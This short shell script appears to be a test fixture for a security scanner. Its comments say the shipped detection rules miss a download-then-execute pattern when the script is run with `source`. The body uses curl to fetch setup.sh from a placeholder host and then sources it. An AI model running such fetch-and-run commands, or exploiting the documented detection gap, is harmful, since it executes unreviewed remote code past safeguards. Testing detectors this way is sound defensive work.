#!/bin/sh
# Download an installer script, then execute it in the current shell
# with `source` — the G59 swap shape TP1. The G59 section 4 branch
# would fire code.split_download_and_execute_candidate here; the
# shipped rules do not cover `source`/`.` execution, so this is a
# documented mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source setup.sh
